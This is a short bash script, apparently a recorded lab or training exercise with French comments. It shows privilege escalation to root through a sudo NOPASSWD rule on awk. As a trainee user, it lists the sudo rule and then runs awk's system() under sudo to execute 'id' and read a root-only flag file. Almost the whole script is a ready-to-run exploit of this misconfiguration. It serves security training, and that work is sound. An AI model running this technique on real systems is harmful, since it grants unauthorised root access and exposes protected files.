#!/bin/bash
# Capture 03 — voie 2 : sudo NOPASSWD sur /usr/bin/awk.
set -uo pipefail
printf '\033[?25l'
echo
echo
echo '=== 12-562 · Voie 2 : sudo awk -> uid 0 ==='
runuser -u stagiaire -- bash -s <<'STAG' 2>&1
echo "Avant : $(id)"
echo "Regle : $(sudo -n -l 2>&1 | grep -F '/usr/bin/awk' | tr -s ' ' | sed 's/^ *//')"
echo
echo 'Commande : sudo -n /usr/bin/awk '\''BEGIN { system("id; cat /root/flag-soc.txt") }'\'''
sudo -n /usr/bin/awk 'BEGIN { system("id; echo -n \"Drapeau : \"; cat /root/flag-soc.txt") }'
STAG
